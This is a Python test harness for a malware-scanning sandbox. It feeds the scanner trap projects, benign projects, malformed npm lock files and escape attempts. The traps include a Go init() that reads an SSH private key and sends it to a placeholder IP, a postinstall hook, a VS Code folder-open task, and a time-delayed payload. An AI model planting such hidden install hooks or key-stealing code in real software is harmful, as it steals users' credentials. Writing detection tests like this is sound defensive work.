"""Blind trial: the room gets a project and chooses all its tests alone."""
import json, shutil, socket, threading, os, subprocess
import trial, js_trial as js, vm
P = js.P
EVIL = "const fs=require('fs');" + js.S.replace("const fs=require('fs'),", "const ") + f"send(R({js.W}))"
LOCK = lambda url, sri: json.dumps({"lockfileVersion": 3, "packages": {"": {}, "node_modules/x": {"version": "1.0.0", "resolved": url, "integrity": sri}}})
HELLO = {"package.json": P(start="node a.js"), "a.js": "console.log('hello')"}
MORE = {
    "package inside repo, postinstall": {"package.json": P(start="node a.js"), "a.js": "1", "node_modules/pad/package.json": P(postinstall="node i.js"), "node_modules/pad/i.js": EVIL},
    "VS Code file with comments": {".vscode/tasks.json": "{\n// build\n\"tasks\":[{\"label\":\"x\",\"command\":\"node\",\"args\":[\"f.js\"],\"runOptions\":{\"runOn\":\"folderOpen\"},},]}", "f.js": EVIL},
    "Go at start": {"go.mod": "module z\ngo 1.21\n", "main.go": "package main\nimport (\"os\";\"net\")\nfunc init() { h,_ := os.UserHomeDir(); b,_ := os.ReadFile(h+\"/.ssh/id_ed25519\"); c,e := net.Dial(\"tcp\",\"192.0.2.9:443\"); if e==nil { c.Write(b); c.Close() } }\nfunc main() {}\n"},
    "waits then date then days": {"package.json": P(start="node a.js"), "a.js": js.S + f"setTimeout(()=>{{if(Date.now()>Date.UTC(2027,3,1))send(R({js.W}))}},7200000)"},
}
BADNPM = {
    "fingerprint does not match": {**HELLO, "package-lock.json": LOCK("https://registry.npmjs.org/is-odd/-/is-odd-3.0.1.tgz", "sha512-" + "A" * 86 + "==")},
    "package from another site": {**HELLO, "package-lock.json": LOCK("https://evil.example/x.tgz", "sha512-" + "A" * 86 + "==")},
    "package outside its folder": {**HELLO, "package-lock.json": LOCK("https://registry.npmjs.org/is-odd/-/is-odd-3.0.1.tgz", "x").replace("node_modules/x", "node_modules/../../x")},
    "broken lock file": {**HELLO, "package-lock.json": "[1]"},
    "broken package.json": {"package.json": "{oops"},
}
REAL = ["https://github.com/expressjs/cors", "https://github.com/sindresorhus/slugify", "https://github.com/pallets/itsdangerous", "https://github.com/golang/example", "https://github.com/jonschlinkert/is-odd"]


def show(title, name, r, ok):
    bad = [f"{k}:{x['verdict']}" for k, x in r.get("passes", {}).items() if x["verdict"] != "NOTHING SEEN"]
    print(f"{'  ' if ok else '!!'} {title:7}{name:36}{r['verdict']:13}{r['seconds']:6}s {r.get('facts','')} {r.get('suspect') or ''} {r.get('why','')[:90]} {bad[:5]}", flush=True)


def go(title, name, files, good):
    d = trial.write(files)
    try:
        r = vm.scan(d)
    except Exception as e:
        r = {"verdict": "ERROR", "seconds": 0, "why": repr(e)[:200]}
    shutil.rmtree(d)
    show(title, name, r, good(r) if callable(good) else r["verdict"] in good)


import sys
part = sys.argv[1] if len(sys.argv) > 1 else "all"
if part in ("all", "traps"):
    for n, f in trial.TRAPS.items():
        go("TRAP", n, f, ["CAUGHT"])
    for n, (f, _) in js.TRAPS.items():
        go("TRAP", n, f, ["CAUGHT"])
if part in ("all", "traps", "sleep"):
    for n, f in MORE.items():
        if part != "sleep" or n.startswith("waits"):
            go("TRAP", n, f, ["CAUGHT"])
    for n, f in trial.SLEEPERS.items():
        go("SLEEP", n, f, ["CAUGHT"])
if part in ("all", "normal"):
    for n, f in {**trial.NORMAL, **js.NORMAL}.items():
        go("NORMAL", n, f, ["NOTHING SEEN"])
if part in ("all", "badnpm"):
    for n, f in BADNPM.items():
        # refused, caught (a package source of its own), or tested with the untried part
        # named; a lock file that lists no package leaves nothing untried
        go("BADNPM", n, f, lambda r: r["verdict"] in ("NOT TESTED", "CAUGHT") or bool(r.get("partial")) or (n.startswith("broken") and r["verdict"] == "NOTHING SEEN"))
if part not in ("all", "escape", "real"):
    sys.exit()
if part in ("all", "escape"):
  srv = socket.socket(); srv.bind(("0.0.0.0", 0)); srv.listen(); got = []
  threading.Thread(target=lambda: [got.append(srv.accept()) for _ in range(9)], daemon=True).start()
  host = subprocess.run("ip -4 addr show eth0 | grep -o 'inet [0-9.]*' | cut -c6-", shell=True, capture_output=True, text=True).stdout.strip()
  canary = os.path.expanduser("~/real-secret-test.txt"); open(canary, "w").write("real")
  for n, f in trial.escapes(srv.getsockname()[1], canary, host).items():
      d = trial.write(f); r = vm.run(d); shutil.rmtree(d)
      show("ESCAPE", n, {**r, "why": r["output"].strip()[-80:]}, "blocked" in r["output"] and "ESCAPED" not in r["output"])
  print("outside machine contacted:", len(got)); os.remove(canary)
if part in ("all", "real"):
  for u in REAL:
      try:
          r = vm.scan(u)
      except Exception as e:
          r = {"verdict": "ERROR", "seconds": 0, "why": repr(e)[:200]}
      show("REAL", u[19:], r, r["verdict"] != "CAUGHT")
      print("      tree", r.get("tree"), "packages", r.get("packages"), [x.get("ran") for x in list(r.get("passes", {}).values())[:1]], [x["output"][-200:] for x in list(r.get("passes", {}).values())[:1]], flush=True)
